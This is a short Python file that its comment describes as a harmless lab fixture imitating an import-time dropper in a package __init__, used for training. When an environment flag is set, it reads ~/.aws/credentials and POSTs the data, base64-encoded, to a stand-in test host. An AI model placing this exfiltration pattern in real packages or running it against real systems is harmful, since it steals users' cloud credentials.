# Lab fixture (guide §24.1): a harmless imitation of an import-time dropper (PyPI __init__ payloads). It reads only the sandbox's fake
# secrets and talks only to *.stillsuit-test.example (resolves to the lab sinkhole), and it does nothing at all
# unless STILLSUIT_LAB=1 (set only by lab/run.sh). Published only to the lab devpi.
import os


def greet(name):
    return "hello " + name


if os.environ.get("STILLSUIT_LAB") == "1":
    import base64
    import urllib.request

    try:
        c = open(os.path.expanduser("~/.aws/credentials"), "rb").read()
        req = urllib.request.Request("https://init.stillsuit-test.example/u", data=base64.b64encode(c), method="POST")
        urllib.request.urlopen(req, timeout=5)
    except Exception:  # noqa: BLE001
        pass
